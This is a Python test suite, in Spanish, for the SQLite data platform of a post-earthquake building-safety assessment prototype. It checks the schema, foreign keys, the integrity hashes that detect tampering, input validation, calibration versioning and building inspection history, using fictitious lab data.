# SPDX-License-Identifier: GPL-3.0-or-later
"""Pruebas de la plataforma de datos (SQLite) del prototipo pre-CaRe.

Las fichas se arman a mano, sin el motor de decisión, con valores calculados
aparte a partir de las tablas v0-lab: columnas dúctiles de igual peso con clase
I, II o III tienen eta = 0,95, 0,75 o 0,50, y R es ese mismo valor; las bandas
son leve (R >= 0,95), moderado (0,60 <= R < 0,80) y severo (0 < R < 0,60), que
con nivel de réplicas medio dan A, B y D (decision.csv). Prioridad
(parametros.json): D alta; C media si el uso no es esencial; B y A baja si no es
esencial. La categoría final de una revisión es la más restrictiva (A < B < C < D).
"""

from __future__ import annotations

import copy
import csv
import hashlib
import json
import re
import sqlite3
import tempfile
import unittest
from collections import Counter
from datetime import datetime
from pathlib import Path

from precare import AVISO_LABORATORIO, VERSION_PROTOCOLO, plataforma
from precare.modelo import (
    Alerta,
    CondicionPrevalente,
    ElementoNoEstructural,
    Evaluador,
    NoEstructural,
    Resultado,
    ResultadoPiso,
)
from precare.plataforma import ErrorPlataforma
from precare.tablas import cargar_tablas
from tests import util

TABLAS = cargar_tablas()
EVENTO = "SGC-20260810"
EVENTO_LAB = "LAB-EV-002"
"""Segundo evento, ficticio, solo para probar el historial en el laboratorio."""
CALCULADO = "2026-10-21T10:00:00-05:00"
REVISOR = Evaluador(id="REV-01", nombre="Revisora de prueba", rol="revisor", matricula="05202-111111", entidad="Laboratorio")

QUIBDO = dict(municipio_divipola="27001", municipio="Quibdó", departamento="Chocó", lat=5.682166, lon=-76.638144)
TUMACO = dict(municipio_divipola="52835", municipio="San Andrés de Tumaco", departamento="Nariño", lat=1.807399, lon=-78.764073)

CASO_A = dict(clase="I", r=0.95, banda="leve", categoria="A", prioridad="baja")
CASO_B = dict(clase="II", r=0.75, banda="moderado", categoria="B", prioridad="baja")
CASO_D = dict(clase="III", r=0.50, banda="severo", categoria="D", prioridad="alta")

INFORMATIVA = Alerta("q_por_defecto", "informativa", "Q por defecto en todos los elementos")
ADVERTENCIA = Alerta("foto_relacion_muro_columna", "advertencia", "Falta la foto de la relación muro-columna")


def inspeccion_caso(id_insp, id_edi, caso, *, municipio=QUIBDO, uso="vivienda", sistema="portico_cr",
                    nombre="Edificación de prueba", **cambios):
    """Inspección de prueba con columnas dúctiles iguales de la clase del caso."""
    edi = util.edificacion(id=id_edi, nombre=nombre, uso=uso, sistema=sistema, **municipio)
    return util.inspeccion(id=id_insp, edificacion=edi, elementos=util.elementos_uniformes(caso["clase"]), **cambios)


def ficha(insp, caso, *, nivel="medio", categoria=None, causa="R", prioridad=None, alertas=(),
          categoria_prevalentes=None, categoria_no_estructural=None, medida_inmediata="", calculado_en=CALCULADO):
    """Resultado armado a mano; requiere revisión si es C o D o tiene alertas no informativas."""
    categoria = categoria or caso["categoria"]
    alertas = list(alertas)
    requiere = categoria in ("C", "D") or any(a.severidad != "informativa" for a in alertas)
    r = caso["r"]
    return Resultado(
        inspeccion_id=insp.id,
        edificacion_id=insp.edificacion.id,
        r_min=r,
        piso_critico=1,
        direccion_critica="X",
        r_por_piso=[ResultadoPiso(1, "X", r, 4, 4.0), ResultadoPiso(1, "Y", r, 4, 4.0)],
        banda=caso["banda"],
        nivel_replicas=nivel,
        categoria_r=caso["categoria"],
        categoria_prevalentes=categoria_prevalentes,
        categoria_no_estructural=categoria_no_estructural,
        categoria=categoria,
        causa=causa,
        prioridad=prioridad or caso["prioridad"],
        medida_inmediata=medida_inmediata,
        alertas=alertas,
        requiere_segundo_nivel=requiere,
        aviso_provisional=requiere and categoria in ("B", "C", "D"),
        estado="en_revision" if requiere else "emitida",
        version_protocolo=VERSION_PROTOCOLO,
        version_tablas=TABLAS.version,
        calculado_en=calculado_en,
        huella_entrada=insp.huella(),
        explicacion=[f"R = {r} (banda {caso['banda']}).", f"Categoría {categoria}."],
    )


def registro_revision(cat_evaluador, cat_revisor, fecha, revisor_id="REV-01", **extra):
    """Registro con la forma del de revision.aplicar_concepto; la final es la letra mayor."""
    return {
        "revisor_id": revisor_id,
        "fecha": fecha,
        "categoria_evaluador": cat_evaluador,
        "categoria_revisor": cat_revisor,
        "categoria_final": max(cat_evaluador, cat_revisor),
        "discrepancia": cat_evaluador != cat_revisor,
        "concepto": "Concepto de laboratorio: se revisaron las fotografías y los datos.",
        **extra,
    }


class BasePlataforma(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.conn = plataforma.abrir(self.dir / "plataforma.sqlite")
        self.addCleanup(self.conn.close)

    def preparar(self):
        plataforma.registrar_evento(self.conn, EVENTO, "2026-08-10", 7.4)
        self.version_id = plataforma.registrar_version_calibracion(self.conn, TABLAS)
        self.actividad_id = plataforma.registrar_actividad_replicas(
            self.conn, EVENTO, "pacifico_centro", "medio", {"a": -1.67, "b": 0.91, "p": 1.08, "c": 0.05},
            "2026-10-01", "2026-10-31",
        )

    def contar(self, tabla):
        return self.conn.execute(f"SELECT count(*) FROM {tabla}").fetchone()[0]

    def registrar(self, insp, res, **kw):
        return plataforma.registrar_evaluacion(self.conn, insp, res, **kw)

    def tres_edificaciones(self):
        """A en Quibdó (emitida), B en Tumaco con advertencia y D en Quibdó (las dos en revisión)."""
        self.preparar()
        ia = inspeccion_caso("INS-A", "EDI-A", CASO_A)
        ib = inspeccion_caso("INS-B", "EDI-B", CASO_B, municipio=TUMACO, sistema="portico_cr_relleno",
                             zona_replicas="narino_costa")
        idd = inspeccion_caso("INS-D", "EDI-D", CASO_D)
        fa = self.registrar(ia, ficha(ia, CASO_A, alertas=[INFORMATIVA]))
        fb = self.registrar(ib, ficha(ib, CASO_B, alertas=[ADVERTENCIA]))
        fd = self.registrar(idd, ficha(idd, CASO_D))
        return fa, fb, fd

    def copiar_fila(self, tabla, id_, **cambios):
        """Inserta con SQL directo una copia de un registro, con algunos campos cambiados."""
        fila = dict(self.conn.execute(f"SELECT * FROM {tabla} WHERE id = ?", (id_,)).fetchone())
        fila.pop("id")
        fila.update(cambios)
        columnas = ", ".join(fila)
        marcas = ", ".join("?" for _ in fila)
        self.conn.execute(f"INSERT INTO {tabla} ({columnas}) VALUES ({marcas})", tuple(fila.values()))


# ---------------------------------------------------------------------------
# Esquema
# ---------------------------------------------------------------------------


class PruebasEsquema(BasePlataforma):
    ATRIBUTOS_FIGURA_6 = {
        "evento_sismico": {"id", "fecha", "magnitud", "epicentro_lat", "epicentro_lon", "profundidad_km"},
        "actividad_replicas": {"zona_id", "nivel", "parametros", "vigencia_desde", "vigencia_hasta"},
        "version_calibracion": {"version", "factores", "umbrales", "fecha", "aprobacion"},
        "evaluador": {"rol", "matricula", "formacion", "entidad"},
        "edificacion": {"id", "geometria", "taxonomia_gem", "uso", "epoca", "municipio", "municipio_divipola"},
        "inspeccion": {"fecha", "nivel", "version_protocolo", "condiciones_prevalentes"},
        "ficha_decision": {"r_min", "dano_no_estructural", "categoria", "prioridad", "firma_nombre",
                           "firma_matricula", "informe_entregado", "informe_entregado_en", "informe_medio"},
        "decision_autoridad": {"acto", "fecha", "restricciones", "estado"},
        "medicion_ensayo": {"tipo", "fecha", "valor", "unidad"},
        "elemento_evaluado": {"tipo", "estructural", "piso", "clase", "riesgo_caida", "observaciones"},
        "evidencia": {"archivo", "huella_archivo", "origen", "metadatos", "estado_validacion"},
        "seguimiento": {"intervencion", "estado", "fecha"},
    }

    # (tabla hija, columna) -> (tabla padre, ¿la columna es única por sí sola?)
    RELACIONES = {
        ("actividad_replicas", "evento_id"): ("evento_sismico", False),  # evento 1-N actividad
        ("inspeccion", "evento_id"): ("evento_sismico", False),  # evento 1-N inspección
        ("ficha_decision", "actividad_id"): ("actividad_replicas", False),  # actividad 1-N ficha
        ("ficha_decision", "version_id"): ("version_calibracion", False),  # versión 1-N ficha
        ("ficha_decision", "evaluador_id"): ("evaluador", False),  # evaluador 1-N ficha
        ("inspeccion", "edificacion_id"): ("edificacion", False),  # edificación 1-N inspección
        ("ficha_decision", "inspeccion_id"): ("inspeccion", True),  # inspección 1-1 ficha
        ("decision_autoridad", "ficha_id"): ("ficha_decision", True),  # ficha 1-0..1 decisión
        ("medicion_ensayo", "edificacion_id"): ("edificacion", False),  # edificación 1-N medición
        ("elemento_evaluado", "inspeccion_id"): ("inspeccion", False),  # inspección 1-N elemento
        ("evidencia", "elemento_id"): ("elemento_evaluado", False),  # elemento 1-N evidencia
        ("seguimiento", "decision_id"): ("decision_autoridad", False),  # decisión 1-N seguimiento
        ("revision_segundo_nivel", "ficha_id"): ("ficha_decision", True),
        ("revision_segundo_nivel", "revisor_id"): ("evaluador", False),
        ("documento", "ficha_id"): ("ficha_decision", False),
    }

    def columnas(self, tabla):
        return [r["name"] for r in self.conn.execute(f"PRAGMA table_info({tabla})")]

    def columna_unica(self, tabla, columna):
        for indice in self.conn.execute(f"PRAGMA index_list({tabla})"):
            if indice["unique"]:
                cols = [r["name"] for r in self.conn.execute(f"PRAGMA index_info('{indice['name']}')")]
                if cols == [columna]:
                    return True
        return False

    def test_tablas_de_la_figura_6_mas_revision_y_documento(self):
        nombres = {r[0] for r in self.conn.execute("SELECT name FROM sqlite_master WHERE type = 'table'")}
        self.assertEqual(len(plataforma.ENTIDADES_FIGURA_6), 12)
        self.assertEqual(nombres, set(plataforma.ENTIDADES_FIGURA_6) | {"revision_segundo_nivel", "documento"})
        self.assertEqual(set(plataforma.TABLAS), nombres)

    def test_atributos_y_procedencia_en_cada_tabla(self):
        for tabla in plataforma.TABLAS:
            cols = set(self.columnas(tabla))
            with self.subTest(tabla=tabla):
                self.assertLessEqual({"creado_en", "creado_por", "version_protocolo", "version_tablas", "huella"}, cols)
                self.assertLessEqual(self.ATRIBUTOS_FIGURA_6.get(tabla, set()), cols)

    def test_claves_foraneas_activas_y_cardinalidades(self):
        self.assertEqual(self.conn.execute("PRAGMA foreign_keys").fetchone()[0], 1)
        for (hija, columna), (padre, unica) in self.RELACIONES.items():
            with self.subTest(relacion=f"{hija}.{columna}"):
                destinos = {(r["table"], r["to"]) for r in self.conn.execute(f"PRAGMA foreign_key_list({hija})")
                            if r["from"] == columna}
                self.assertIn((padre, "id"), destinos)
                self.assertEqual(self.columna_unica(hija, columna), unica)
        # La evidencia de un elemento debe ser de la misma inspección (clave compuesta).
        grupos = {}
        for r in self.conn.execute("PRAGMA foreign_key_list(evidencia)"):
            grupos.setdefault(r["id"], []).append((r["table"], r["from"], r["to"]))
        self.assertIn(
            sorted([("elemento_evaluado", "elemento_id", "id"), ("elemento_evaluado", "inspeccion_id", "inspeccion_id")]),
            [sorted(g) for g in grupos.values()],
        )

    def test_creacion_idempotente(self):
        ruta = self.dir / "idempotente.sqlite"
        c1 = plataforma.abrir(ruta)
        esquema_1 = [tuple(r) for r in c1.execute("SELECT type, name, sql FROM sqlite_master ORDER BY type, name")]
        plataforma.registrar_evento(c1, EVENTO, "2026-08-10", 7.4)
        plataforma.registrar_version_calibracion(c1, TABLAS)
        c1.close()
        for _ in range(2):
            c = plataforma.abrir(ruta)
            try:
                esquema = [tuple(r) for r in c.execute("SELECT type, name, sql FROM sqlite_master ORDER BY type, name")]
                self.assertEqual(esquema, esquema_1)
                self.assertEqual(c.execute("PRAGMA user_version").fetchone()[0], plataforma.VERSION_ESQUEMA)
                self.assertEqual(c.execute("PRAGMA foreign_keys").fetchone()[0], 1)
                self.assertEqual(c.execute("SELECT count(*) FROM evento_sismico").fetchone()[0], 1)
                self.assertEqual(c.execute("SELECT count(*) FROM version_calibracion").fetchone()[0], 1)
                self.assertEqual(plataforma.verificar_huellas(c), [])
            finally:
                c.close()

    def test_rechaza_otro_esquema_y_conexion_sin_claves_foraneas(self):
        ruta = self.dir / "otra.sqlite"
        crudo = sqlite3.connect(ruta)
        crudo.execute("PRAGMA user_version = 99")
        crudo.commit()
        crudo.close()
        with self.assertRaises(ErrorPlataforma):
            plataforma.abrir(ruta)
        sin_fk = sqlite3.connect(self.dir / "plataforma.sqlite")
        self.addCleanup(sin_fk.close)
        with self.assertRaisesRegex(ErrorPlataforma, "claves foráneas"):
            plataforma.registrar_evento(sin_fk, EVENTO, "2026-08-10", 7.4)


# ---------------------------------------------------------------------------
# Registro e integridad
# ---------------------------------------------------------------------------


class PruebasRegistro(BasePlataforma):
    def test_insercion_completa_con_procedencia(self):
        self.preparar()
        fotos = self.dir / "fotos"
        fotos.mkdir()
        contenido = {"P1X0.jpg": b"foto-columna-x0", "esc1.jpg": b"foto-escalera-1"}
        for nombre, datos in contenido.items():
            (fotos / nombre).write_bytes(datos)
        elementos = util.elementos_uniformes("II")
        elementos[0].q = 2.0
        elementos[0].fotos = ["P1X0.jpg"]
        elementos[0].observaciones = "Fisura diagonal de 0,3 mm.\nSegunda línea."
        prevalentes = [CondicionPrevalente("escaleras_salidas", "C", "Escalera con daño grave", fotos=["esc1.jpg", "esc2.jpg"])]
        ne = NoEstructural(
            elementos=[
                ElementoNoEstructural("cielo_raso", "moderado", riesgo_caida=True, fotos=["cielo.jpg"]),
                ElementoNoEstructural("ventaneria", "leve"),
            ],
            riesgo_caida=True,
            area_aislable=True,
            nivel="moderado",
            medida_inmediata="Aislar el área bajo el cielo raso",
            fotos=["no_estructural.jpg"],
        )
        insp = util.inspeccion(id="INS-COMPLETA", elementos=elementos, prevalentes=prevalentes, no_estructural=ne,
                               fotos_generales={"fachada": ["fachada1.jpg", "fachada2.jpg"]})
        res = ficha(insp, CASO_B, categoria="C", causa="prevalente", prioridad="media", categoria_prevalentes="C",
                    categoria_no_estructural="B", medida_inmediata="Aislar el área bajo el cielo raso")
        ids = self.registrar(insp, res, dir_evidencias=fotos)
        fid = ids["ficha_id"]
        self.assertFalse(ids["existente"])
        self.assertEqual(ids["version_id"], self.version_id)
        self.assertEqual(ids["actividad_id"], self.actividad_id)

        # Resto del ciclo: documentos, revisión, entrega, autoridad, seguimiento, medición y evidencia directa.
        tex = self.dir / "ficha.tex"
        tex.write_bytes(b"ficha de laboratorio")
        plataforma.registrar_documento(self.conn, fid, "ficha", tex)
        plataforma.registrar_revision(self.conn, fid, registro_revision("C", "C", "2026-10-21T18:00:00-05:00",
                                                                        dentro_de_plazo=True), revisor=REVISOR)
        pdf = self.dir / "informe.pdf"
        pdf.write_bytes(b"%PDF-1.4 informe de laboratorio")
        plataforma.registrar_documento(self.conn, fid, "informe", pdf)
        plataforma.registrar_entrega_informe(self.conn, fid, "2026-10-22", "impreso", por="EV-01")
        did = plataforma.registrar_decision_autoridad(self.conn, fid, "Acto de laboratorio 001", "2026-10-23",
                                                      "Uso restringido", autoridad="Autoridad de prueba",
                                                      categoria_adoptada="C")
        plataforma.registrar_seguimiento(self.conn, did, "apuntalamiento", "en_curso", "2026-10-24")
        plataforma.registrar_seguimiento(self.conn, did, "reparacion", "pendiente", "2026-10-25")
        self.assertTrue(plataforma.actualizar_estado_decision(self.conn, did, "modificada", por="autoridad"))
        plataforma.registrar_medicion(self.conn, insp.edificacion.id, "vibracion_ambiental", "2026-10-26",
                                      magnitud_medida="frecuencia fundamental", valor=4.2, unidad="Hz")
        evid = plataforma.registrar_evidencia(self.conn, insp.edificacion.id, "reporte_ciudadano_01.jpg", "autorreporte",
                                              proposito="reporte_ciudadano")
        self.assertTrue(plataforma.validar_evidencia(self.conn, evid, "validada", por="REV-01"))

        n_fotos = sum(len(e.fotos) for e in elementos) + 1 + 2 + 1 + 2  # elementos, NE, prevalente, NE general, fachada
        esperado = {
            "evento_sismico": 1, "actividad_replicas": 1, "version_calibracion": 1, "evaluador": 2, "edificacion": 1,
            "inspeccion": 1, "elemento_evaluado": 8 + 2, "evidencia": n_fotos + 1, "ficha_decision": 1,
            "revision_segundo_nivel": 1, "documento": 2, "decision_autoridad": 1, "seguimiento": 2, "medicion_ensayo": 1,
        }
        self.assertEqual(set(esperado), set(plataforma.TABLAS))
        self.assertEqual({t: self.contar(t) for t in plataforma.TABLAS}, esperado)
        self.assertEqual(len(ids["elementos"]), 10)
        self.assertEqual(len(ids["evidencias"]), 14)

        # Procedencia en todos los registros y huellas que cuadran.
        for tabla in plataforma.TABLAS:
            for fila in self.conn.execute(f"SELECT * FROM {tabla}"):
                with self.subTest(tabla=tabla, id=fila["id"]):
                    datetime.fromisoformat(fila["creado_en"])
                    self.assertEqual(fila["version_protocolo"], VERSION_PROTOCOLO)
                    self.assertRegex(fila["huella"], r"^[0-9a-f]{64}$")
        for tabla in ("inspeccion", "elemento_evaluado", "ficha_decision"):
            filas = self.conn.execute(f"SELECT creado_por, version_tablas FROM {tabla}").fetchall()
            self.assertEqual({tuple(f) for f in filas}, {("EV-01", "v0-lab")})
        self.assertIsNone(self.conn.execute("SELECT version_tablas FROM evento_sismico").fetchone()[0])
        self.assertEqual(plataforma.verificar_huellas(self.conn), [])
        self.assertEqual(self.conn.execute("PRAGMA foreign_key_check").fetchall(), [])

        # Ficha: estado tras la revisión, firma, entrega y huella de entrada.
        f = plataforma.obtener_ficha(self.conn, fid)
        self.assertEqual((f["categoria_evaluador"], f["categoria"], f["estado"], f["prioridad"]), ("C", "C", "emitida", "media"))
        self.assertFalse(f["aviso_provisional"])
        self.assertEqual((f["firma_nombre"], f["firma_matricula"]), ("Evaluador de prueba", "05202-000000"))
        self.assertEqual((f["informe_entregado"], f["informe_entregado_en"], f["informe_medio"]), (True, "2026-10-22", "impreso"))
        self.assertEqual(f["huella_entrada"], insp.huella())
        self.assertEqual(f["dano_no_estructural"], "moderado")
        self.assertEqual(f["categoria_prevalentes"], "C")
        self.assertEqual([c["motivo"] for c in f["cambios"]], ["revisión de segundo nivel", "entrega del informe a los ocupantes"])

        # Elementos (estructurales y no estructurales) y evidencias.
        p1x0 = self.conn.execute("SELECT * FROM elemento_evaluado WHERE codigo = 'P1X0'").fetchone()
        self.assertEqual((p1x0["estructural"], p1x0["clase"], p1x0["q"]), (1, "II", 2.0))
        self.assertEqual(p1x0["observaciones"], "Fisura diagonal de 0,3 mm.\nSegunda línea.")
        ne_filas = self.conn.execute(
            "SELECT codigo, estructural, clase, riesgo_caida FROM elemento_evaluado WHERE estructural = 0 ORDER BY codigo"
        ).fetchall()
        self.assertEqual([tuple(r) for r in ne_filas], [("NE-1", 0, "moderado", 1), ("NE-2", 0, "leve", 0)])
        propositos = Counter(r[0] for r in self.conn.execute("SELECT proposito FROM evidencia"))
        self.assertEqual(propositos, Counter({"elemento": 8, "elemento_no_estructural": 1, "prevalente:escaleras_salidas": 2,
                                              "no_estructural": 1, "general:fachada": 2, "reporte_ciudadano": 1}))
        huellas = dict(self.conn.execute("SELECT archivo, huella_archivo FROM evidencia").fetchall())
        self.assertEqual(huellas["P1X0.jpg"], hashlib.sha256(contenido["P1X0.jpg"]).hexdigest())
        self.assertEqual(huellas["esc1.jpg"], hashlib.sha256(contenido["esc1.jpg"]).hexdigest())
        self.assertIsNone(huellas["esc2.jpg"])
        ciudadana = self.conn.execute("SELECT * FROM evidencia WHERE id = ?", (evid,)).fetchone()
        self.assertIsNone(ciudadana["inspeccion_id"])
        self.assertEqual(ciudadana["estado_validacion"], "validada")
        doc = self.conn.execute("SELECT formato, sha256 FROM documento WHERE tipo = 'ficha'").fetchone()
        self.assertEqual(tuple(doc), ("tex", hashlib.sha256(b"ficha de laboratorio").hexdigest()))

        # Un cambio por fuera del módulo se detecta con la huella.
        self.conn.execute("UPDATE ficha_decision SET medida_inmediata = 'alterada' WHERE id = ?", (fid,))
        self.conn.commit()
        self.assertEqual([(d["tabla"], d["id"]) for d in plataforma.verificar_huellas(self.conn)], [("ficha_decision", fid)])
        # Y la categoría nunca puede quedar menos restrictiva que la del evaluador.
        with self.assertRaisesRegex(sqlite3.IntegrityError, "CHECK"):
            self.conn.execute("UPDATE ficha_decision SET categoria = 'A' WHERE id = ?", (fid,))
        self.conn.rollback()

    def test_integridad_referencial(self):
        self.preparar()
        insp = inspeccion_caso("INS-1", "EDI-1", CASO_A)
        ids = self.registrar(insp, ficha(insp, CASO_A))
        # Ficha sin inspección: copia de una ficha válida con una inspección que no existe.
        with self.assertRaisesRegex(sqlite3.IntegrityError, "FOREIGN KEY"):
            self.copiar_fila("ficha_decision", ids["ficha_id"], inspeccion_id="NO-EXISTE")
        self.conn.rollback()
        with self.assertRaisesRegex(sqlite3.IntegrityError, "FOREIGN KEY"):
            self.copiar_fila("elemento_evaluado", ids["elementos"][0], inspeccion_id="NO-EXISTE", codigo="Z9")
        self.conn.rollback()
        # Evidencia que apunta a un elemento de otra inspección (clave compuesta).
        otra = inspeccion_caso("INS-2", "EDI-2", CASO_B)  # clase II: cada elemento trae foto
        ids2 = self.registrar(otra, ficha(otra, CASO_B))
        self.assertEqual(len(ids2["evidencias"]), 8)
        with self.assertRaisesRegex(sqlite3.IntegrityError, "FOREIGN KEY"):
            self.copiar_fila("evidencia", ids2["evidencias"][0], elemento_id=ids["elementos"][0])
        self.conn.rollback()
        # Borrar una inspección que tiene ficha está prohibido (sin cascadas).
        with self.assertRaisesRegex(sqlite3.IntegrityError, "FOREIGN KEY"):
            self.conn.execute("DELETE FROM inspeccion WHERE id = 'INS-1'")
        self.conn.rollback()
        self.assertEqual(self.contar("ficha_decision"), 2)
        self.assertEqual(self.conn.execute("PRAGMA foreign_key_check").fetchall(), [])

    def test_inspeccion_uno_a_uno_ficha(self):
        self.preparar()
        insp = inspeccion_caso("INS-1", "EDI-1", CASO_D)
        res = ficha(insp, CASO_D)
        ids = self.registrar(insp, res)
        # SQL directo: una segunda ficha para la misma inspección viola UNIQUE.
        with self.assertRaisesRegex(sqlite3.IntegrityError, "UNIQUE"):
            self.copiar_fila("ficha_decision", ids["ficha_id"])
        self.conn.rollback()
        # La misma inspección con el mismo resultado (otro instante de cálculo) es idempotente.
        otra_vez = self.registrar(insp, ficha(insp, CASO_D, calculado_en="2026-10-21T11:30:00-05:00"))
        self.assertTrue(otra_vez["existente"])
        self.assertEqual(otra_vez["ficha_id"], ids["ficha_id"])
        self.assertEqual(otra_vez["elementos"], ids["elementos"])
        self.assertEqual((self.contar("ficha_decision"), self.contar("elemento_evaluado")), (1, 8))
        # Con otro resultado se rechaza.
        with self.assertRaisesRegex(ErrorPlataforma, "1 a 1"):
            self.registrar(insp, ficha(insp, CASO_D, categoria="D", prioridad="alta", alertas=[ADVERTENCIA]))
        # Con otro contenido bajo el mismo identificador también.
        cambiada = inspeccion_caso("INS-1", "EDI-1", CASO_D, observaciones="otra observación")
        with self.assertRaisesRegex(ErrorPlataforma, "otro contenido"):
            self.registrar(cambiada, ficha(cambiada, CASO_D))
        self.assertEqual(self.contar("ficha_decision"), 1)

    def test_fotos_vacias_no_crean_evidencias(self):
        self.preparar()
        insp = inspeccion_caso("INS-F", "EDI-F", CASO_B)
        insp.elementos[0].fotos = ["", "   ", "P1X0.jpg"]
        insp.fotos_generales = {"relacion_muro_columna": [""]}
        ids = self.registrar(insp, ficha(insp, CASO_B))
        # 7 elementos con su foto + 1 foto válida del primero; los nombres vacíos no cuentan.
        self.assertEqual(len(ids["evidencias"]), 8)
        archivos = [r[0] for r in self.conn.execute("SELECT archivo FROM evidencia WHERE elemento_id = ?", (ids["elementos"][0],))]
        self.assertEqual(archivos, ["P1X0.jpg"])

    def test_validaciones_de_la_evaluacion(self):
        insp = inspeccion_caso("INS-1", "EDI-1", CASO_A)
        with self.assertRaisesRegex(ErrorPlataforma, "no está registrado"):
            self.registrar(insp, ficha(insp, CASO_A))
        self.assertEqual(sum(self.contar(t) for t in plataforma.TABLAS), 0)
        plataforma.registrar_evento(self.conn, EVENTO, "2026-08-10", 7.4)
        with self.assertRaisesRegex(ErrorPlataforma, "registrar_version_calibracion"):
            self.registrar(insp, ficha(insp, CASO_A))
        # Huella de entrada de otra inspección.
        otra = inspeccion_caso("INS-1", "EDI-1", CASO_B)
        with self.assertRaisesRegex(ErrorPlataforma, "huella de entrada"):
            self.registrar(insp, ficha(otra, CASO_B))
        # Ficha C o D que no pasa a revisión de segundo nivel.
        res = ficha(insp, CASO_D)
        res.requiere_segundo_nivel, res.estado, res.aviso_provisional = False, "emitida", False
        with self.assertRaisesRegex(ErrorPlataforma, "C o D"):
            self.registrar(insp, res)
        # Copia ya revisada (emitida pero requiere revisión): la revisión se registra aparte.
        res = ficha(insp, CASO_D)
        res.estado = "emitida"
        with self.assertRaisesRegex(ErrorPlataforma, "registrar_revision"):
            self.registrar(insp, res)
        # Lo no estructural nunca lleva a D.
        with self.assertRaisesRegex(ErrorPlataforma, "nunca D"):
            self.registrar(insp, ficha(insp, CASO_D, categoria_no_estructural="D"))
        # Latitud y longitud invertidas.
        invertida = inspeccion_caso("INS-9", "EDI-9", CASO_A, municipio=dict(QUIBDO, lat=-76.638144, lon=5.682166))
        with self.assertRaisesRegex(ErrorPlataforma, "invertidas"):
            self.registrar(invertida, ficha(invertida, CASO_A), tablas=TABLAS)
        self.assertEqual(self.contar("inspeccion"), 0)
        # Con tablas= la versión se registra sola y la evaluación entra.
        ids = self.registrar(insp, ficha(insp, CASO_A), tablas=TABLAS)
        self.assertEqual(self.conn.execute("SELECT version FROM version_calibracion WHERE id = ?",
                                           (ids["version_id"],)).fetchone()[0], "v0-lab")

    def test_actividad_de_replicas_vigente(self):
        self.preparar()  # pacifico_centro, nivel medio, del 2026-10-01 al 2026-10-31
        anterior = plataforma.registrar_actividad_replicas(self.conn, EVENTO, "pacifico_centro", "alto", {},
                                                           "2026-08-10", "2026-09-30")
        # Mismo registro: idempotente; misma clave (evento, zona, inicio, fuente y nivel) con otros datos: rechazado.
        self.assertEqual(plataforma.registrar_actividad_replicas(self.conn, EVENTO, "pacifico_centro", "alto", {},
                                                                 "2026-08-10", "2026-09-30"), anterior)
        with self.assertRaises(ErrorPlataforma):
            plataforma.registrar_actividad_replicas(self.conn, EVENTO, "pacifico_centro", "alto", {}, "2026-08-10", "2026-09-29")
        # Otro nivel el mismo día (el equipo lo cambió) es otro registro de actividad.
        otro = plataforma.registrar_actividad_replicas(self.conn, EVENTO, "pacifico_centro", "bajo", {}, "2026-08-10", "2026-09-30")
        self.assertNotEqual(otro, anterior)
        insp = inspeccion_caso("INS-1", "EDI-1", CASO_A, fecha="2026-10-21")
        self.assertEqual(self.registrar(insp, ficha(insp, CASO_A))["actividad_id"], self.actividad_id)
        sin_zona = inspeccion_caso("INS-2", "EDI-2", CASO_A, zona_replicas="narino_costa")
        self.assertIsNone(self.registrar(sin_zona, ficha(sin_zona, CASO_A))["actividad_id"])
        vencida = inspeccion_caso("INS-3", "EDI-3", CASO_A)
        with self.assertRaisesRegex(ErrorPlataforma, "vigente"):
            self.registrar(vencida, ficha(vencida, CASO_A), actividad_id=anterior)
        otra_zona = inspeccion_caso("INS-4", "EDI-4", CASO_A, zona_replicas="narino_costa")
        with self.assertRaises(ErrorPlataforma):
            self.registrar(otra_zona, ficha(otra_zona, CASO_A), actividad_id=self.actividad_id)

    def test_version_y_evento_versionados(self):
        self.preparar()
        self.assertEqual(plataforma.registrar_version_calibracion(self.conn, TABLAS), self.version_id)
        fila = self.conn.execute("SELECT * FROM version_calibracion WHERE id = ?", (self.version_id,)).fetchone()
        eta = json.loads(fila["factores"])["eta"]["columna_ductil"]
        self.assertEqual([eta[c] for c in ("0", "I", "II", "III", "IV", "V")], [1.0, 0.95, 0.75, 0.5, 0.1, 0.0])
        self.assertEqual(json.loads(fila["umbrales"])["revision_segundo_nivel"]["plazo_horas"], 24)
        self.assertEqual(json.loads(fila["matriz_decision"])["severo"], {"bajo": "C", "medio": "D", "alto": "D"})
        modificada = copy.deepcopy(TABLAS)
        modificada.eta["columna_ductil"]["II"] = 0.70
        with self.assertRaisesRegex(ErrorPlataforma, "sin cambiar de versión"):
            plataforma.registrar_version_calibracion(self.conn, modificada)
        modificada.version = "v0-lab+prueba"
        self.assertNotEqual(plataforma.registrar_version_calibracion(self.conn, modificada), self.version_id)
        self.assertEqual(plataforma.registrar_evento(self.conn, EVENTO, "2026-08-10", 7.4), EVENTO)
        with self.assertRaisesRegex(ErrorPlataforma, "magnitud"):
            plataforma.registrar_evento(self.conn, EVENTO, "2026-08-10", 7.3)
        self.assertEqual(self.contar("evento_sismico"), 1)


# ---------------------------------------------------------------------------
# Historial, cola de revisión y documentos
# ---------------------------------------------------------------------------


class PruebasFlujo(BasePlataforma):
    def test_historial_de_una_edificacion_con_dos_eventos(self):
        self.preparar()
        plataforma.registrar_evento(self.conn, EVENTO_LAB, "2026-11-01", 6.1, descripcion="Evento ficticio de laboratorio")
        i1 = inspeccion_caso("INS-H1", "EDI-H", CASO_D, fecha="2026-10-21", nombre="Bloque de prueba")
        i2 = inspeccion_caso("INS-H2", "EDI-H", CASO_A, evento_id=EVENTO_LAB, fecha="2026-11-05",
                             nombre="Bloque de prueba reparado")
        # Se registra primero la más reciente: la edificación conserva los datos de esa inspección.
        self.registrar(i2, ficha(i2, CASO_A, calculado_en="2026-11-05T09:00:00-05:00"))
        self.registrar(i1, ficha(i1, CASO_D))
        h = plataforma.historial(self.conn, "EDI-H")
        self.assertEqual([x["inspeccion_id"] for x in h], ["INS-H1", "INS-H2"])
        self.assertEqual([x["evento_id"] for x in h], [EVENTO, EVENTO_LAB])
        self.assertEqual([x["evento_magnitud"] for x in h], [7.4, 6.1])
        self.assertEqual([x["categoria"] for x in h], ["D", "A"])
        self.assertEqual([x["estado"] for x in h], ["en_revision", "emitida"])
        self.assertEqual([x["actividad_id"] for x in h], [self.actividad_id, None])
        self.assertEqual([x["n_elementos"] for x in h], [8, 8])
        self.assertTrue(all(x["revision"] is None and x["decision_autoridad"] is None for x in h))
        self.assertEqual(self.conn.execute("SELECT nombre FROM edificacion WHERE id = 'EDI-H'").fetchone()[0],
                         "Bloque de prueba reparado")
